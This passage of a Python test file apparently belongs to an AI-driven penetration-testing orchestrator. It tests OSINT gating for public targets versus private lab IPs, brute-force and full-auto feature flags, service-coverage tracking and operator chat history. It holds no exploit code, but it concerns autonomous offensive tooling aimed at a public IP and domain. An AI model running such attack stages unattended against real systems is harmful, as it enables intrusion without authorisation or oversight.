        orch_mod.COVERAGE_ENGINE = _orig


def test_osint_runs_for_domain_not_for_private_ip():
    orch = _loop_orch()
    # Private lab IP → skip OSINT
    lab = make_session(ip="192.168.1.10")
    assert orch._should_run_osint(lab) is False
    # Public domain target → run OSINT
    dom = make_session(ip="74.206.228.78")
    dom.target_domain = "drhmonegyi.cc"
    assert orch._should_run_osint(dom) is True
    # Bare public hostname
    host = make_session(ip="example.com")
    assert orch._should_run_osint(host) is True


def test_osint_block_shows_only_in_osint_stage_for_domain():
    orch = _loop_orch()
    s = make_session(ip="74.206.228.78")
    s.target_domain = "drhmonegyi.cc"
    s.current_stage = "osint"
    block = orch._osint_context_block(s)
    assert "OSINT" in block and "drhmonegyi.cc" in block and "crt.sh" in block
    # Once past OSINT, the block disappears
    s.current_stage = "enumeration"
    assert orch._osint_context_block(s) == ""
    # Private IP never shows it
    lab = make_session(ip="192.168.1.10"); lab.current_stage = "osint"
    assert orch._osint_context_block(lab) == ""


def test_feature_flags_default_coverage_on_and_bruteforce_opt_in():
    import core.orchestrator as orch_mod
    flags = orch_mod.get_feature_flags()
    assert flags["coverage_engine"] is True and flags["bruteforce_enabled"] is False

    _covled = orch_mod.COVERAGE_ENGINE
    try:
        gname = orch_mod.set_feature_flag("coverage_engine", False)
        assert gname == "COVERAGE_ENGINE"
        assert orch_mod.COVERAGE_ENGINE is False
        assert orch_mod.get_feature_flags()["coverage_engine"] is False
        # unknown flag rejected
        assert orch_mod.set_feature_flag("bogus", True) is None
    finally:
        orch_mod.set_feature_flag("coverage_engine", _covled)


def test_full_auto_feature_flag_is_runtime_toggleable():
    import core.orchestrator as orch_mod
    original = orch_mod.FULL_AUTO_MODE
    try:
        assert orch_mod.set_feature_flag("full_auto_mode", not original) == "FULL_AUTO_MODE"
        assert orch_mod.get_feature_flags()["full_auto_mode"] == (not original)
    finally:
        orch_mod.set_feature_flag("full_auto_mode", original)


def test_coverage_engine_off_is_noop():
    import core.orchestrator as orch_mod
    orch = _loop_orch()
    s = make_session(services=[svc(445, "smb", host="10.0.0.5")])
    s.discovered_services = [{"service": "smb", "port": 445, "host": "10.0.0.5"}]
    orch.sessions[s.session_id] = s
    _orig = orch_mod.COVERAGE_ENGINE
    orch_mod.set_feature_flag("coverage_engine", False)  # force off for this test
    try:
        orch._ensure_coverage(s)
        assert s.service_coverage == {}
        assert orch._coverage_context_block(s) == ""
    finally:
        orch_mod.set_feature_flag("coverage_engine", _orig)


def test_chat_history_records_question_and_answer():
    orch = _loop_orch()
    s = make_session(services=[svc(80, "http")])
    orch.sessions[s.session_id] = s
    orch.ai_connector.ask_raw_async = AsyncMock(return_value={"answer": "42 findings"})
    _run(orch.answer_operator_question(s.session_id, "how many findings?"))
    roles = [m["role"] for m in s.chat_history]
    texts = [m["text"] for m in s.chat_history]
    assert roles == ["user", "ai"]
    assert "how many findings?" in texts[0] and "42 findings" in texts[1]
    # exposed to the frontend via to_dict
    assert s.to_dict()["chat_history"] == s.chat_history


def test_chat_history_records_error_answer_on_failure():
    orch = _loop_orch()
    s = make_session(); orch.sessions[s.session_id] = s
    orch.ai_connector.ask_raw_async = AsyncMock(side_effect=RuntimeError("boom"))
    res = _run(orch.answer_operator_question(s.session_id, "status?"))
    assert res["status"] == "error"
    # question still recorded, plus an error reply — transcript never half-drops
    assert s.chat_history[0]["role"] == "user"
    assert s.chat_history[-1]["role"] == "ai" and "boom" in s.chat_history[-1]["text"]


def test_create_episode_summary_uses_session_episode_size():
    """Regression: _create_episode_summary referenced self._EPISODE_SIZE (an
    orchestrator attr that doesn't exist) → AttributeError crashed the whole
    command loop and failed the session. Must read session._EPISODE_SIZE."""
    orch = _loop_orch()
    s = make_session(services=[svc(80, "http")])
    orch.sessions[s.session_id] = s
    s.commands_executed = [
        {"command": f"cmd{i}", "output": f"out{i}", "success": True}
        for i in range(6)
    ]
    summary = orch._create_episode_summary(s.session_id)  # must not raise
    assert summary and "EPISODE 1 SUMMARY" in summary
    assert s.episode_summaries and s.episode_summaries[-1] == summary
